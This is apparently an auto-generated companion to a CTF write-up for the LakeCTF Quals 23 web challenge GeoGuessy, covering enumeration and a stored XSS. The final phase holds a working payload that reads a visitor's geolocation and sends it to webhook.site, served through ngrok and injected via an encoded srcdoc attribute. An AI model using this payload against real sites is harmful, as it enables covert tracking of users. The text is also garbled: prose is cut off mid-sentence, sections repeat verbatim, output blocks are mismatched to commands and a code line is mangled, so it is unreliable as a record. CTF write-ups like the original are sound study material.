# GeoGuessy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A8731778618DB2C9`
> Repository: siunam321/CTF-Writeups
> Original path: LakeCTF-Quals-23/web/GeoGuessy/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LakeCTF-Quals-23/web/GeoGuessy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** LakeCTF Quals 23
**Difficulty:** 

## Description

Contributor: @siunam, @ani, @charif, @d4rk, @kroot, @mixy1, @Seb, @Colonneil, @flocto, @Foo, @M0ud4, @mirkhoff, @null_awe, @SuperBeetleGamer 11 solves / 472 points Author: pilvar Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★

## Concept

Contributor: @siunam, @ani, @charif, @d4rk, @kroot, @mixy1, @Seb, @Colonneil, @flocto, @Foo, @M0ud4, @mirkhoff, @null_awe, @SuperBeetleGamer 11 solves / 472 points Author: pilvar Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★

## Objective

Reproduce the documented solution for GeoGuessy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Geolocate the Bot With Stored XSS

## Tools

file, docker

## Phases

### enumeration: Enumeration

Home page: In here, we can either login to an account or register a new one. When we clicked the "Login" button, it brings us to /login: Hmm... We need a secret token to login. How about the "Register" button? When we clicked that button, it'll bring us to /register, which will set a new cookie called token, generate a random username, and a secret token. Let's click the "home" button! In here, we can see that there's a button called "Create new challenge", and a link called "Settings", which re

Documented artifact:
{
    "latitude":46.557867544393076,
    "longitude":46.126174004122106,
    "img":"",
    "OpenLayersVersion":"2.10",
    "winText":""
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:09(HKT)]
└> file handout.tar.gz          
handout.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10741760
┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:11(HKT)]
└> tar xf handout.tar.gz 
┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:14(HKT)]
└> ls -lah handout
total 20K
drwxr-xr-x 3 siunam nam 4.0K Nov  5 00:15 .
drwxr-xr-x 3 siunam nam 4.0K Nov  6 13:19 ..
-rw-r--r-- 1 siunam nam  884 Nov  3 06:52 compose.yml
-rw-r--r-- 1 siunam nam  910 Nov  3 06:48 Dockerfile
drwxr-xr-x 8 siunam nam 4.0K Nov  5 00:15 GeoGuessy
...
[...]
environment:
  - "PREMIUM_PIN=012-023-034" # diffrent on remote
  - "FLAG=<REDACTED_FLAG>" # diffrent on remote
  - "LATLON=12.454545,12.454545" # different on remote
  - "VIRTUAL_HOST=localhost" #remote uses "VIRTUAL_HOST=chall.polygl0ts.ch"
  - "VIRTUAL_PORT=9011"
  - "CHALL_URL=http://localhost:9011" # remote uses "CHALL_URL=https://chall.polygl0ts.ch:9011"
[...]
...
[...]
sanitizeHTML = (input) => input.replaceAll("","&gt;")

router.get('/challenge', async (req, res) => {
    if (!req.

### enumeration: Enumeration (command 2)

Home page: In here, we can either login to an account or register a new one. When we clicked the "Login" button, it brings us to /login: Hmm... We need a secret token to login. How about the "Register" button? When we clicked that button, it'll bring us to /register, which will set a new cookie called token, generate a random username, and a secret token. Let's click the "home" button! In here, we can see that there's a button called "Create new challenge", and a link called "Settings", which re

Documented artifact:
{
    "username":"DefiniteCriticism3726",
    "duelID":"610d48948375bb2f2da7429a8c9cf909"
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:09(HKT)]
└> file handout.tar.gz          
handout.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10741760
┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:11(HKT)]
└> tar xf handout.tar.gz 
┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:14(HKT)]
└> ls -lah handout
total 20K
drwxr-xr-x 3 siunam nam 4.0K Nov  5 00:15 .
drwxr-xr-x 3 siunam nam 4.0K Nov  6 13:19 ..
-rw-r--r-- 1 siunam nam  884 Nov  3 06:52 compose.yml
-rw-r--r-- 1 siunam nam  910 Nov  3 06:48 Dockerfile
drwxr-xr-x 8 siunam nam 4.0K Nov  5 00:15 GeoGuessy
...
[...]
environment:
  - "PREMIUM_PIN=012-023-034" # diffrent on remote
  - "FLAG=<REDACTED_FLAG>" # diffrent on remote
  - "LATLON=12.454545,12.454545" # different on remote
  - "VIRTUAL_HOST=localhost" #remote uses "VIRTUAL_HOST=chall.polygl0ts.ch"
  - "VIRTUAL_PORT=9011"
  - "CHALL_URL=http://localhost:9011" # remote uses "CHALL_URL=https://chall.polygl0ts.ch:9011"
[...]
...
[...]
sanitizeHTML = (input) => input.replaceAll("","&gt;")

router.get('/challenge', async (req, res) => {
    if (!req.

### enumeration: Enumeration (command 3)

Home page: In here, we can either login to an account or register a new one. When we clicked the "Login" button, it brings us to /login: Hmm... We need a secret token to login. How about the "Register" button? When we clicked that button, it'll bring us to /register, which will set a new cookie called token, generate a random username, and a secret token. Let's click the "home" button! In here, we can see that there's a button called "Create new challenge", and a link called "Settings", which re

Documented artifact:
 has challenged you to a game! Click here to play!

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:09(HKT)]
└> file handout.tar.gz          
handout.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10741760
┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:11(HKT)]
└> tar xf handout.tar.gz 
┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:14(HKT)]
└> ls -lah handout
total 20K
drwxr-xr-x 3 siunam nam 4.0K Nov  5 00:15 .
drwxr-xr-x 3 siunam nam 4.0K Nov  6 13:19 ..
-rw-r--r-- 1 siunam nam  884 Nov  3 06:52 compose.yml
-rw-r--r-- 1 siunam nam  910 Nov  3 06:48 Dockerfile
drwxr-xr-x 8 siunam nam 4.0K Nov  5 00:15 GeoGuessy
...
[...]
environment:
  - "PREMIUM_PIN=012-023-034" # diffrent on remote
  - "FLAG=<REDACTED_FLAG>" # diffrent on remote
  - "LATLON=12.454545,12.454545" # different on remote
  - "VIRTUAL_HOST=localhost" #remote uses "VIRTUAL_HOST=chall.polygl0ts.ch"
  - "VIRTUAL_PORT=9011"
  - "CHALL_URL=http://localhost:9011" # remote uses "CHALL_URL=https://chall.polygl0ts.ch:9011"
[...]
...
[...]
sanitizeHTML = (input) => input.replaceAll("","&gt;")

router.get('/challenge', async (req, res) => {
    if (!req.

### analysis: Geolocate the Bot With Stored XSS

Setup a static web server that hosting this payload.html geolocate JavaScript code: When the bot visit this payload.html, it'll send its longitude and latitude to our webhook URL. Use Ngrok to port forward our static web server to the internet: Create a new challenge with the XSS payload, and grab the challenge ID: XSS payload in OpenLayersVersion: Convert HTML entities back to text: In this XSS payload, we inject the srcdoc attribute into the tag. Inside that srcdoc attribute, we create a new e

Documented artifact:

  
    
      function sendDataToWebhook(bodyData) {
        navigator.sendBeacon("https://webhook.site/", bodyData);
      }
      function onsuccess(position) {
        sendDataToWebhook(`${position.coords.longitude} ${position.coords.latitude}`);    
      }
      function onerror(error) {
        sendDataToWebhook(`${error.code} ${error.message}`);
      }

      function geolocate(){
        navigator.geolocation.getCurrentPosition(onsuccess, onerror, {enableHighAccuracy:true});
      }
      
      geolocate()

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|0:47:45(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://ed80-{Redacted}.ngrok-free.app -> http://localhost:80        
[...]

### analysis: Geolocate the Bot With Stored XSS (command 2)

Setup a static web server that hosting this payload.html geolocate JavaScript code: When the bot visit this payload.html, it'll send its longitude and latitude to our webhook URL. Use Ngrok to port forward our static web server to the internet: Create a new challenge with the XSS payload, and grab the challenge ID: XSS payload in OpenLayersVersion: Convert HTML entities back to text: In this XSS payload, we inject the srcdoc attribute into the tag. Inside that srcdoc attribute, we create a new e

Documented artifact:
{
    "latitude":37.507338192034396,
    "longitude":145.6575352656073,
    "img":"foobar",
    "OpenLayersVersion":"2.13\"srcdoc=\"&lt;iframe src&equals;&quot;https&colon;&sol;&sol;ed80-{Redacted}&period;ngrok-free&period;app&sol;payload&period;html&quot; allow&equals;&quot;geolocation &ast;&quot;&gt;&lt;&sol;iframe&gt;\" allow=\"geolocation *\"",
    "winText":"blah"
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|0:47:45(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://ed80-{Redacted}.ngrok-free.app -> http://localhost:80        
[...]

### analysis: Geolocate the Bot With Stored XSS (command 3)

Setup a static web server that hosting this payload.html geolocate JavaScript code: When the bot visit this payload.html, it'll send its longitude and latitude to our webhook URL. Use Ngrok to port forward our static web server to the internet: Create a new challenge with the XSS payload, and grab the challenge ID: XSS payload in OpenLayersVersion: Convert HTML entities back to text: In this XSS payload, we inject the srcdoc attribute into the tag. Inside that srcdoc attribute, we create a new e

Documented artifact:
"srcdoc="&lt;iframe src&equals;&quot;https&colon;&sol;&sol;ed80-{Redacted}&period;ngrok-free&period;app&sol;payload&period;html&quot; allow&equals;&quot;geolocation &ast;&quot;&gt;&lt;&sol;iframe&gt;" allow="geolocation *"

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|0:47:45(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://ed80-{Redacted}.ngrok-free.app -> http://localhost:80        
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LakeCTF-Quals-23/web/GeoGuessy/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LakeCTF-Quals-23/web/GeoGuessy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
